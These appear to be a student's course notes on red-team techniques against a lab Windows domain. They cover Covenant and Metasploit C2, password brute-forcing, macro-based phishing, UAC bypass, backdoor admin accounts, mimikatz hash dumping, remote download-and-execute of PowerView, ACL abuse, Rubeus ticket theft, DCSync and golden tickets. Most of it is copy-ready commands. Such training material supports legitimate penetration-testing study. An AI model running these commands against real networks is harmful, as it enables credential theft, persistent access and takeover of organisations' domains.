# Movement, Pivoting and Persistence

Notes for the Movement, Pivoting and Persistence Course:

## Topics:

1. [Intro to C2](#Intro-to-C2)
2. [Gaining Foothold](#Gaining-Foothold)
3. [Enumeration, Privilege Escalation and Persistence](#Enumeration-Privilege-Escalation-and-Persistence)
4. [Domain Enumeration](#Domain-Enumeration)
5. [Movement, Pivoting and Persistence in Domain](#Movement-Pivoting-and-Persistence-in-Domain)

<br>

## Intro to C2

* C2 (Command and Control) - techniques & tools used to persist & communicate in target environment; tools such as Covenant and Metasploit can be used.

* Covenant dashboard includes components like Grunts, Listeners and Taskings.

* Grunts are user sessions that we have with target machine; Taskings keep track of all the commands run, with outputs.

* Covenant offers a lot of other inbuilt tools & options that can be used to interact with target machine, making C2 easier.

* In Windows, session isolation is practised; only system processes & services are executed in Session 0; user logs on to other sessions.

* In Covenant, we have session integrity as well - there are low, medium, high and System session integrities, according to the privileges of the session.

<br>

## Gaining Foothold

* We can generate a wordlist of names by enumerating the given website - this can be used later during password spraying or brute-forcing.

* For creating possible usernames, we can use a tool like [NameMash](https://gist.github.com/superkojiman/11076951).

* Using ZAP or Burp Suite, we can then brute-force the Roundcube Webmail login page with the generated usernames and a list of common passwords - this gives us a set of valid creds.

* Once we have access to Roundcube Webmail, we can create a phishing campaign using [Out-Word.ps1](https://github.com/samratashok/nishang/blob/master/Client/Out-Word.ps1) tool, which allows us to inject our payload into a .doc file; we can do this phishing campaign using a .hta file as well.

* The injected payload should allow us to give a reverse shell when the victim opens the .doc file and enables the macro.

<br>

## Enumeration, Privilege Escalation and Persistence

* For local enumeration with Covenant, we can use ```Seatbelt``` in our grunt - this gives us a lot of output to go through.

* For local enumeration with Metasploit, we can do the following:

  ```shell
  # in reverse shell session on Metasploit

  sysinfo

  getuid

  ipconfig
  # check for new subnets

  arp
  # check for other devices on same network

  netstat -ano

  run post/windows/gather/enum_services
  # enumerate running services

  run post/windows/gather/enum_applications
  # enumerate installed apps

  run post/windows/gather/enum_domains
  # might not work

  route

  # more enum
  ```

* AutoLogon exploitation:

  ```shell
  # use PowerView in Covenant

  powershell invoke-allchecks
  # this gives us the Autologon creds

  # can use Seatbelt as well
  Seatbelt WindowsAutoLogon
  ```

* AlwaysInstallElevated exploitation:

  ```shell
  # use sharpup in Covenant
  # similar to PowerView

  sharpup audit
  # shows AlwaysInstallElevated registry count 1

  # generate a malicious installer using msfvenom
  # and upload it to target and run it
  ```

* UAC bypass:

  ```shell
  # in Metasploit

  sessions -i 1
  # access existing session

  run post/multi/recon/local_exploit_suggester
  # use bypass uac exploit

  # background session using Ctrl+Z

  use exploit/windows/local/bypassuac_dotnet_profiler

  # config exploit options

  exploit -j

  # gives new session
  
  sessions -i 4

  getuid
  # still not system

  ps
  # we can view system processes

  migrate 580
  # migrate to any system process

  getuid
  # we are system now
  ```

* New user persistence:

  ```shell
  # in existing remote session in Covenant

  shellcmd net users newuser Password123! /add

  shell net users
  # shows newly created user

  shell net localgroup administrators newuser /add
  # add to administrators group
  ```

* Dumping hashes:

  ```shell
  # in Metasploit session

  run post/windows/gather/win_privs

  getsystem

  getuid
  # system user

  hashdump
  # dumps hashes

  load kiwi
  # load mimikatz

  help
  # view all commands

  creds_all
  # this dumps hashes as well

  lsa_dump_sam
  # hashes can be cracked using Hashcat or JtR
  ```

<br>

## Domain Enumeration

* Downloading files with PowerShell:

  ```ps
  certutil.exe -urlcache -f http://192.168.3.28/powerview.ps1 powerview.ps1
  
  wget http://192.168.3.28/powerview.ps1 -OutFile powerview.ps1

  iex (New-Object Net.WebClient).DownloadString('http://192.168.3.28/powerview.ps1')
  # we can use PowerView commands now
  ```

* Further enumeration:

  ```ps
  # using PowerView

  get-netuser
  # enumerating users

  get-netuser | select cn
  # list only names

  get-netuser | select -expandproperty samaccountname
  # list only usernames

  find-userfield -SearchField description "password"
  # search for passwords in account descriptions
  ```

  ```ps
  get-netgroup
  # enumerating groups

  get-netgroup -UserName 's.chisholm'
  # get groups containing user

  get-netgroup -GroupName 'it admins' -FullData
  # enumerating single group
  ```

  ```ps
  get-netcomputer
  # enum domain computers

  get-netcomputer -FullData

  get-netcomputer -OperatingSystem "*Windows 10*"
  # enum domain computers with Win 10 OS

  invoke-sharefinder
  # enum shares

  invoke-sharefinder -ExcludeStandard -ExcludePrint -ExcludeIPC -Verbose

  invoke-filefinder
  # list interesting files
  ```

  ```ps
  Invoke-EnumerateLocalAdmin
  # enumerate local admin users

  get-netgpo
  # enum group policy objects
  ```

  ```ps
  get-objectacl
  # enum ACLs

  get-objectacl -SamAccountName "engineering" -ResolveGUIDs

  get-netdomain
  # enum domain

  get-domainpolicy

  get-domainsid
  ```

* PowerShell remoting:

  ```ps
  # in PowerShell
  Enter-PSSession -ComputerName workstation-02 -Credential mayorsec\themayor
  # we get remote session after entering creds

  # alternative command
  Invoke-Command -ScriptBlock {whoami;hostname} -ComputerName workstation-02 -Credential mayorsec\themayor
  ```

<br>

## Movement, Pivoting and Persistence in Domain

* ```Bloodhound``` used to visualize domain, its objects and relations between them:

  ```shell
  # upload sharphound.exe to victim system through shell

  sharphound.exe -c all
  # uses all collection methods
  # this creates a .zip file, which needs to be downloaded to attacker system

  # in attacker
  # start neo4j
  neo4j console

  bloodhound
  # runs and opens bloodhound in browser
  # use neo4j creds

  # drag and drop downloaded zip file in bloodhound gui
  ```

* In ```Bloodhound```, we can use the prebuilt queries to explore the relationships; queries like ```Find Shortest Paths to Domain Admins``` can be vital.

* Under any group, we can view the ```Abuse Info``` section under Help to get tips on privesc.

* Abusing ACLs:

  ```ps
  # upload Powerview to victim

  . .\powerview.ps1
  # load Powerview

  net user s.chisholm /domain
  # get domain info for victim user
  # based off of bloodhound info

  # this user is part of Sales
  # which has GenericAll relation to Engineering

  net group engineering s.chisholm /add /domain
  # add user to Engineering
  # this group has GenericAll to another group

  net group "IT ADMINS" s.chisholm /add /domain
  # add user to another group

  # this group has GenericAll relation to particular user
  # we can use Force Change Password method

  $SecPassword = ConvertTo-SecureString 'FallOutBoy1!' -AsPlainText -Force
  # store password of current user in variable

  $cred = New-Object System.Management.Automation.PSCredential('mayorsec\s.chisholm', $SecPassword)

  $UserPass = ConvertTo-SecureString 'NewPassword1!' -AsPlainText -Force
  # new password for target user

  Set-DomainUserPassword -Identity j.taylor -AccountPassword $UserPass -Credential $cred
  # force change password for user 'j.taylor'

  net user j.taylor /domain
  # part of Administrators

  Enter-PSSession -ComputerName dc01 -Credential mayorsec\j.taylor
  # enter remote PS session
  # we now have a session as j.taylor

  # this user, as part of Administrators, has WriteDacl to Domain Admins group
  # we can abuse that

  net group "Domain Admins" j.taylor /add /domain

  net group j.taylor /domain
  # part of Domain Admins now
  ```

* In ```Bloodhound```, the query ```Shortest Paths to Unconstrained Delegation Systems``` shows us how to exploit unconstrained delegation - for this to work, the target system needs to have the ```TrustedForDelegation``` property set to True:

  ```ps
  # assuming we have shell already on target system
  # in Covenant
  # upload ms-rprn.exe tool and PowerView

  powershell get-netcomputer -unconstrained -properites dnshostname
  # check for systems with unconstrained delegation

  shell ms-rprn.exe \\dc01 \\workstation-02
  # where dc01 is the target and workstation-02 is the current system

  rubeus dump /service:krbtgt
  # dumps ticket

  maketoken administrator mayorsec randompass
  # token impersonation

  rubeus ptt /ticket:<ticket>
  # use ticket found from the dump earlier
  # pass the ticket

  # domain admin

  dcsync mayorsec\krbtgt
  # dumps krbtgt hashes
  ```

* Golden ticket persistence:

  ```ps
  # after getting domain admin
  # upload invoke-mimikatz.ps1 and powerview.ps1 tools

  . .\powerview.ps1

  get-domainsid
  # reqd for ticket attack

  . .\invoke-mimikatz.ps1

  Invoke-Mimikatz -Command '"kerberos::golden /user:administrator /domain:mayorsec.local /sid:<domain SID> /krbtgt:<NTLM hash for krbtgt> /ptt"'
  # full admin priv by pass the ticket

  ls \\dc01\C$
  # verify admin priv
  ```



































































